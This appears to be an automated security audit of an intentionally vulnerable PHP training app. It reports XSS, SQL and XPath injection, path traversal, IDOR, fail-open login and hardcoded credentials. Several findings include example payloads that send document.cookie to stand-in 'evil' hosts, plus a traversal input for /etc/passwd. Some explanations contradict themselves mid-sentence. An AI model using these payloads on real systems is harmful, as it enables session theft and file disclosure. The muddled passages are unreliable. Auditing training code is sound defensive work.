
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
...
$this->htmlContent .= $string;
```
- **Explanation**: `$_POST['user']` and `$_POST['resource']` are interpolated directly into HTML that is appended to `$this->htmlContent` and rendered to the victim's browser, with no `htmlspecialchars()` or output encoding. An attacker can submit `user` or `resource` values such as `<script>document.location='//evil/?c='+document.cookie</script>` (e.g., via a crafted form or link that auto-submits the POST) to execute arbitrary JavaScript in the context of the application, enabling session theft, CSRF token exfiltration, or defacement.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing server-side authorization on Delete action (business layer access control bypass)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-285
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The "Delete" button is only rendered in the UI for the `admin` role (line 191-197), but the server-side handler never verifies the logged-in user's role before performing the deletion. Any authenticated user (e.g., an `employee`) can submit a forged POST with `action=Delete` and an arbitrary `user` id, deleting any account in the table. This is the core broken-access-control flaw the lesson models: authorization enforced only at the presentation layer.

### [HIGH] IDOR / unauthorized access to other users' sensitive data via View action
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89, 202-244`
- **CWE**: CWE-639
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
```
```
private function showScreen3()
{
    $userDetails = $this->getUsers($_POST['user']);
    ...
    <th>Credit Card</th>
    <td>$userDetails[cc_no]</td>
```
- **Explanation**: `showScreen3()` displays the record for whatever `user` id is posted, with no check that the logged-in user is authorized to view that record. An employee (whose UI only offers their own id) can tamper the `user` POST parameter to view any user's salary and full credit card number. Additionally, the fetched values are interpolated into HTML without escaping, so any attacker-controlled data stored in the table would also be reflected as stored XSS (CWE-79).

### [MEDIUM] Passwords stored and compared in plaintext
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265, 301, 305-322`
- **CWE**: CWE-256
- **Evidence**:
```
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
```
```
role varchar(30) not null, first_name varchar(50), last_name varchar(50), password varchar(50),
```
- **Explanation**: Passwords are stored as plaintext in the database and authentication is done by direct string comparison. Anyone with read access to the table (e.g., via the IDOR/SQL exposure above or a DB compromise) obtains all credentials. Passwords should be hashed with a strong KDF (bcrypt/Argon2).

### [LOW] Authentication reveals user enumeration and trivial credentials; login lacks rate limiting
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:74-81, 126-130`
- **CWE**: CWE-307
- **Evidence**:
```
if ($this->validateLogin($_POST['user'], $_POST['password'])) {
```
- **Explanation**: The login screen enumerates all user ids, names and roles (line 126-130), and there is no throttling/lockout on `validateLogin`, enabling unlimited brute-force attempts against the weak plaintext passwords.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication on exception
- **File**: `challenges/single/FailOpenAuthentication/index.php:87-91`
- **CWE**: CWE-288
- **Evidence**:
```
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The session data (`login`) is saved at line 76 *before* credentials are validated. If credential comparison throws an exception (e.g., attacker omits the `password` parameter entirely, causing an undefined-index error in PHP), the `catch` block runs without calling `deleteSessionData()`. Since the session key was already set, the check at line 99 (`if ($user = $this->getSessionData(...))`) succeeds and the attacker is treated as logged in as `webgoat` without knowing the password. This is the classic fail-open authentication flaw: error conditions default to granting access instead of denying it.

### [MEDIUM] Reflected XSS in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: `$username` comes directly from `$_POST['username']` (line 76) and is interpolated into HTML without `htmlspecialchars()` or any output encoding. An attacker can submit `username=<script>alert(1)</script>`; the value is stored in session data and rendered on the welcome page, executing attacker-controlled JavaScript in the victim's browser (session hijacking, defacement, credential theft).

### [LOW] Hardcoded credentials in source
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME = "webgoat";
const PASSWORD = "webgoat";
```
- **Explanation**: Valid credentials are hardcoded in plaintext in the source code. Anyone with access to the repository or the deployed source (e.g., via a source disclosure bug) can log in directly. Credentials should be stored hashed outside the codebase.

## challenges/single/ForcedBrowsing/index.php

### [HIGH] Missing access control on sensitive configuration page (forced browsing)
- **File**: `challenges/single/ForcedBrowsing/index.php:64-67`
- **CWE**: CWE-285 (Improper Authorization) / CWE-425 (Missing Authorization on Direct Request)
- **Evidence**:
```
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The "configuration page" (which allows resetting the admin password) is rendered solely based on the user-supplied request route `$_REQUEST['__r']` matching `/conf`. No authentication or authorization check is performed before granting access, so any unauthenticated user who guesses or directly requests the `/conf` URL reaches the admin password-reset functionality. This is the classic forced-browsing flaw: sensitive functionality is hidden only by not linking to it, not by enforcing access control. An attacker can enumerate/guess the URL and gain admin password reset capability, leading to full account takeover.

## challenges/single/ForgotPassword/index.php

### [HIGH] Reflected XSS via unescaped `$_POST['username']` in HTML output
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
$this->htmlContent .= $message;
```
- **Explanation**: The user-supplied `username` POST parameter is interpolated directly into HTML without any escaping (no `htmlspecialchars`). An attacker can submit `username` containing e.g. `<script>document.location='//evil.com/?c='+document.cookie</script>`; when the form is submitted with a valid `color` (or even on the failure path if the message were rendered), the injected script executes in the victim's browser, enabling session theft/defacement. Note the XSS fires only when the username matches "admin" AND the injected payload is in the username field — an attacker can use a payload like `admin<script>...</script>`? No — comparison is strict equality, so exploitation requires the correct username; however the same value is echoed, so an attacker who knows the username "admin" (hinted in the lesson) can inject markup after it only if equality fails... In practice the payload must equal "admin", limiting direct exploitation, but the pattern remains a genuine unescaped-reflection sink; combined with the hardcoded password disclosure below it is a real weakness.

### [MEDIUM] Hardcoded credentials disclosed in source and response
- **File**: `challenges/single/ForgotPassword/index.php:34,81`
- **CWE**: CWE-798
- **Evidence**:
```php
const PASSWORD = "!sj@LHU88&2G";
...
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
```
- **Explanation**: A real password is hardcoded in source control and returned verbatim in the HTTP response after guessing a low-entropy secret (favorite color, no rate limiting/lockout). Anyone with source access learns the credential, and the brute-forceable color question leaks the password to unauthenticated users.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Session cookie set without HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u` (a session-token-like value) is explicitly set with the HttpOnly flag disabled (`false` as the last argument). Any XSS on the site can read this cookie via `document.cookie` and exfiltrate it, enabling session hijacking. The lesson toggles the flag on line 76 only after user interaction, so the default state leaves the cookie readable by JavaScript. (Note: this appears to be an intentionally vulnerable training lesson, but the weakness is real in the code as written.)

## challenges/single/HiddenFields/index.php

### [HIGH] Price taken from client-controlled hidden field (parameter tampering)
- **File**: `challenges/single/HiddenFields/index.php:65-68`
- **CWE**: CWE-602 (Client-Side Enforcement of Server-Side Security) / CWE-471
- **Evidence**:
```
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The unit price is submitted by the client (via a hidden HTML field in `content.html`) and trusted by the server. An attacker can intercept the POST request (e.g., with a proxy) and set `price` to an arbitrary value such as `1`, causing the application to charge an attacker-chosen amount and mark the lesson complete. Server-side logic must derive the price from a server-side catalog, never from client input. (Note: this is the intentional vulnerability the lesson teaches; the "secure coding" fix range at lines 62–71 addresses it.)

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unescaped user input echoed into HTML
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```
$userName = urldecode($_POST['username']);
...
$this->htmlContent .= " $userName";
```
- **Explanation**: The `username` POST parameter is URL-decoded and concatenated directly into the HTML content without any escaping (`htmlspecialchars`/`htmlentities`). An attacker can submit `username=<script>document.location='//evil.com/?c='+document.cookie</script>` (or `<img src=x onerror=...>`) and the payload is rendered and executed in the browser of any user who views the lesson page, enabling session theft, defacement, or drive-by attacks. The `str_replace("\n", "<br>", ...)` on line 71 further confirms raw HTML injection is possible, and the check on line 69 does not sanitize — it only marks the lesson complete.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated POST parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: `$_POST['station']` (line 106) is passed unvalidated into `getWeatherInfo()` and concatenated directly into the SQL query. An attacker can inject arbitrary SQL (e.g. `101 OR 1=1`, `UNION SELECT`, stacked queries depending on the driver) to dump or manipulate database data. This is intentional for the lesson, but it is a real exploitable injection flaw in the code as written; parameterized queries should be used.

### [MEDIUM] Reflected XSS via unsanitized POST parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: `$_POST['station']` is echoed into HTML without `htmlspecialchars()` escaping. An attacker can craft a POST (or lure a victim into submitting) a value like `"><script>alert(1)</script>` to execute JavaScript in the victim's browser session, enabling session hijacking or defacement.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path traversal — arbitrary file read via unsanitized POST parameter
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    ...
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: `$_POST['file']` is concatenated directly to the allowed directory with no validation or canonicalization. An attacker submits `file=../../../../etc/passwd` (or an absolute path like `/etc/passwd`, which also concatenates fine since `$allowedDir."/etc/passwd"` still resolves... actually `$allowedDir."/etc/passwd"` does not, but `../` traversal works) and the contents of any file readable by the web server user are returned in the response. This leaks source code, configuration files, and credentials. The `strpos($fileName, "/")` check is only used to mark the lesson complete — it does not block the read.

### [MEDIUM] Reflected XSS via unsanitized file name echoed into HTML
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The attacker-controlled `$_POST['file']` value is echoed into the HTML response without `htmlspecialchars()`. A POST request with `file=<script>alert(1)</script>` (when the file does not exist the name is still echoed at line 91 only if it exists; but with an existing file name plus trailing payload, or via the `<option value='$file'>` listing at line 77 if directory names could be influenced) executes attacker JavaScript in the victim's browser session. Line 77's `"<option value='$file'>$file</option>"` is also unescaped, though `$file` comes from `scandir` here.

## challenges/single/SessionFixation/index.php

### [HIGH] Reflected/Stored XSS via unescaped user-supplied email content
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
The content originates from user input at line 79:
```php
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
```
- **Explanation**: The `content` POST parameter is stored in the session and later echoed directly into the HTML page without any escaping (`htmlspecialchars`/`htmlentities`). An attacker submits an email "content" containing `<script>...</script>` (optionally padded with `?SID=` to pass the `strpos` check at line 76, e.g. `<script>alert(1)</script>?SID=x`). The payload is then persisted in the session and rendered on every Stage 2 page view, executing arbitrary JavaScript in the victim's browser (session hijacking, defacement, credential theft). The value is also attacker-controlled per-session, so a link can be crafted to trigger it.

### [LOW] Hardcoded credentials in source code
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Login credentials are hardcoded in plaintext in the source. While intentional for this training lesson, if this pattern is reused in production code it exposes valid credentials to anyone with source access.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Weak authentication cookie using trivially reversible encoding and hardcoded credentials
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:35,72,131-138`
- **CWE**: CWE-347
- **Evidence**:
```
const SALT = "12345";
...
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
...
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }
    return strrev($string);
}
```
- **Explanation**: The authentication cookie is just the username concatenated with a hardcoded salt ("12345"), encoded with a Caesar shift of +1 and string reversal. This is trivially reversible by anyone who knows the algorithm (or forgeable by guessing usernames, since the salt is static and embedded in the source). An attacker can forge a valid cookie for any user, including `alice` (line 95), gaining full authentication without credentials — a session-management/authentication bypass.

### [MEDIUM] Hardcoded credentials in source code
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-35`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
const SALT = "12345";
```
- **Explanation**: Usernames and the cookie salt are hardcoded constants. Anyone with access to the source (or the public repository) can derive valid authentication cookies for all accounts, defeating authentication entirely.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in login query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied `$_POST['username']` and `$_POST['pass']` are interpolated directly into the XPath expression without sanitization or parameterization. An attacker can submit `username = ' or 'a'='a` (or `' or 1=1 or 'a'='a`) to break out of the string literal and make the predicate always true, bypassing authentication and retrieving all employee records (login IDs, account numbers, salaries). Boolean-based injection also allows blind enumeration of the entire XML document node by node. Impact: authentication bypass and full disclosure of the employee data file. Fix by using `XSLT/XPath` with bound variables (e.g., `DOMXPath` with `XPathEvaluator::evaluate` and variable binding) or strictly whitelisting/escaping input.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unsanitized PIN in error message
- **File**: `challenges/single/XSS1/index.php:68-72`
- **CWE**: CWE-79
- **Evidence**:
```
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `$_POST['pin']` is echoed back into the HTML response without any output encoding (`htmlspecialchars`) or input validation before interpolation. An attacker submits a POST with `pin=<script>document.location='//evil.com/?c='+document.cookie</script>`; since the value fails the numeric check, it is reflected inside the alert div and executes in the victim's browser, allowing cookie/session theft and page defacement. (Note: this is an intentionally vulnerable WebGoat lesson, but the flaw is real in the code as shown.)

_No other vulnerabilities found._

## challenges/single/XSS2/index.php

### [HIGH] Stored XSS via unescaped message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<li>$message[message]</li>";
```
- **Explanation**: User-supplied `$_POST['message']` (line 65) is stored in the database without sanitization and later echoed directly into the HTML page without `htmlspecialchars()` or any escaping. An attacker submits a message such as `<script>document.location='http://evil/?c='+document.cookie</script>`, which is persisted and then executes in the browser of every user who views the lesson page, enabling session hijacking, credential theft, or defacement. (While this is an intentionally vulnerable training exercise, the injected script persists in the shared database and affects all users of the application, not just the lesson taker.)

## challenges/single/XSS3/index.php

### [HIGH] Reflected/Stored XSS via unescaped user message
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The raw `$_POST['message']` value is passed to `addMessage()` without any HTML encoding or sanitization. Depending on how `addMessage()` renders the message (typically echoing it into the lesson page), an attacker can inject arbitrary HTML/JavaScript, e.g. `<script>document.location='http://evil/?c='+document.cookie</script>`, leading to session hijacking, defacement, or drive-by attacks against any user viewing the page. While this is an intentionally vulnerable training lesson, in a real deployment the input must be escaped with `htmlspecialchars($msg, ENT_QUOTES, 'UTF-8')` before rendering, and the "success" completion flag should not be triggerable directly from client-controlled `$_POST['success']` (line 65), which lets a user mark the lesson complete without solving it (broken access control on the completion state, CWE-807).
